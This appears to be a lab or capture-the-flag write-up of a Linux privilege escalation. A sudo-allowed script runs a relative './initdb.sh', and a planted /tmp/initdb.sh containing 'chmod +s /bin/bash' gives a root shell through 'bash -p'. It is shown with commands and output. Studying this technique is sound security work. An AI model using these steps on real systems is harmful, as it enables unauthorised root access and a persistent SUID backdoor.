# Sudo script executes a relative file from the current directory

## Inspect the allowed command and its script

The observed `sudo -l` output allowed a root-run system check without a password:

```text
Matching Defaults entries for USER on HOST:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User USER may run the following commands on HOST:
    (ALL) NOPASSWD: /usr/bin/syscheck
```

The retrieved `/usr/bin/syscheck` showed the executable branch. It contained no `cd` and called `./initdb.sh` when no process of that name was running:

```bash
#!/bin/bash

if [ "$EUID" -ne 0 ]; then
  exit 1
fi

last_modified_time=$(/usr/bin/find /boot -name 'vmlinuz*' -exec stat -c %Y {} + | /usr/bin/sort -n | /usr/bin/tail -n 1)
formatted_time=$(/usr/bin/date -d "@$last_modified_time" +"%d/%m/%Y %H:%M")
/usr/bin/echo "Last Kernel Modification Time: $formatted_time"

disk_space=$(/usr/bin/df -h / | /usr/bin/awk 'NR==2 {print $4}')
/usr/bin/echo "Available disk space: $disk_space"

load_average=$(/usr/bin/uptime | /usr/bin/awk -F'load average:' '{print $2}')
/usr/bin/echo "System load average: $load_average"

if ! /usr/bin/pgrep -x "initdb.sh" &>/dev/null; then
  /usr/bin/echo "Database service is not running. Starting it..."
  ./initdb.sh 2>/dev/null
else
  /usr/bin/echo "Database service is running."
fi

exit 0
```

The literal `./` points to the current directory. That source line, the lack of a directory change in the script, and the successful run from `/tmp` below show why placing `initdb.sh` there worked. The `secure_path` setting in `sudo -l` did not affect this relative file lookup.

## Supply the relative script

The observed file search printed no matching paths:

```bash
find / -type f -name initdb.sh 2>/dev/null
```

With no existing file found, the operator created `/tmp/initdb.sh`, changed into `/tmp`, and invoked the allowed command with `sudo`:

```bash
echo '#!/bin/bash' > /tmp/initdb.sh
echo 'chmod +s /bin/bash' >> /tmp/initdb.sh
chmod 777 /tmp/initdb.sh
cd /tmp
sudo /usr/bin/syscheck
ls -la /bin/bash
/bin/bash -p
id
```

The observed output confirmed that the conditional branch ran and Bash gained the SUID bit:

```text
Database service is not running. Starting it...
-rwsr-sr-x 1 root root ... /bin/bash
uid=1000(USER) gid=1000(USER) euid=0(root) egid=0(root)
```
